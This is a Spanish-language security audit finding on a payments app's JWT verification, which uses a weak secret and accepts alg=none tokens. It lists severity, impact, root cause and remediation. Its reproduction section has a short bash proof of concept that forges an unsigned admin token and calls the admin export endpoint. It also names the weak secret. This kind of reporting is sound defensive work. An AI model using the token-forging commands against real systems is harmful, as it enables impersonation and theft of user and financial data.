# FINV-004 — JWT con secreto débil y aceptación de `alg=none`

| Campo | Valor |
|---|---|
| **Severidad** | **Crítica — CVSS v3.1 = 9.1** |
| **Vector** | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` |
| **OWASP** | A02:2021 (Cryptographic Failures), A07:2021 (WSTG-ATHN-04) |
| **MITRE ATT&CK** | T1550 (Use Alternate Authentication Material), T1078 (Valid Accounts) |
| **Ubicación** | `entorno/app-pagos/auth.py` (`verificar_token`) |
| **Estado** | Confirmado y reproducido |

## Descripción
La verificación de JSON Web Tokens tiene dos fallas que se combinan:
- **FINV-004a:** el secreto HS256 es débil y predecible (`finvia`), además
  expuesto en el bucket vía FINV-001. Permite firmar tokens arbitrarios.
- **FINV-004b:** el verificador **acepta tokens con `alg=none`** (sin firma). Un
  atacante forja un token con los claims que desee (p. ej. `rol=admin`) y la API
  lo da por válido.

## Impacto
Suplantación total de identidad y de rol **sin conocer contraseñas**. Combinado
con FINV-005 (el endpoint admin solo mira el claim `rol`), se exfiltró el export
administrativo completo (usuarios, `api_keys`, cuentas, CLABEs).

## Reproducción (resumen)
```bash
# Token con alg=none y rol=admin (firma vacía):
H=$(printf '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' | tr '/+' '_-')
P=$(printf '{"sub":99,"rol":"admin","email":"x@evil.test","exp":9999999999}' | base64 | tr -d '=' | tr '/+' '_-')
curl -s localhost:8080/api/admin/export -H "Authorization: Bearer $H.$P."
```
Script: `../ataques/04_jwt_none.py` · Evidencia: `../evidencias/*_jwt_none_escalada_FINV-004-005.json`.

## Causa raíz
Implementación insegura de verificación de tokens (acepta algoritmo no firmado)
y gestión débil de secretos criptográficos.

## Remediación (≤ 90 días)
- **Rechazar `alg=none`** y fijar el algoritmo esperado en el servidor (allow-list de `alg`).
- Secreto HS256 largo y aleatorio en gestor de secretos, **o** migrar a **RS256/EdDSA** (firma asimétrica).
- Rotación de claves y expiración corta; invalidar tokens tras rotación.

## Controles relacionados
ISO/IEC 27001:2022 Anexo A: **A.8.24** (uso de criptografía), **A.8.5**
(autenticación segura), **A.8.26**. NIST CSF: **PR.AC-1**, **PR.DS-2**.
